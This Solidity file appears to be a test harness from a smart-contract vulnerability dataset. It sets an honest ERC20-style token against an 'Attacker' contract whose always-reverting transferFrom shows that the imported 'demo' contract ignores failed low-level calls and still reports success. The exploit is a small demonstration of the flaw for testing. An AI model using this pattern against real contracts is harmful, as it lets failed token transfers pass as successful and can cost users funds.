pragma solidity ^0.4.24;

import "../dataset/unchecked_low_level_calls/0xd5967fed03e85d1cce44cab284695b41bc675b5c.sol";

// A well-behaved ERC20-style token used for the honest functional test.
contract GoodToken {
    mapping(address => uint) public balanceOf;
    mapping(address => mapping(address => uint)) public allowance;

    function mint(address to, uint v) public {
        balanceOf[to] += v;
    }

    function approve(address spender, uint v) public returns (bool) {
        allowance[msg.sender][spender] = v;
        return true;
    }

    function transferFrom(address from, address to, uint v) public returns (bool) {
        require(balanceOf[from] >= v);
        require(allowance[from][msg.sender] >= v);
        balanceOf[from] -= v;
        allowance[from][msg.sender] -= v;
        balanceOf[to] += v;
        return true;
    }
}

// Malicious token: its transferFrom ALWAYS reverts. Because demo ignores the
// return status of the low-level call, demo.transfer still reports success.
// A fixed demo (that checks the call result) would revert instead.
contract Attacker {
    bool public swallowed;

    function transferFrom(address, address, uint) public returns (bool) {
        revert("transfer failed");
    }

    function attack(address demoAddr, address recipient) public returns (bool) {
        address[] memory tos = new address[](1);
        tos[0] = recipient;
        // Use this malicious contract itself as the token (caddress).
        bool r = demo(demoAddr).transfer(address(this), address(this), tos, 100);
        swallowed = r; // true on the vulnerable contract, since the revert was swallowed
        return r;
    }
}
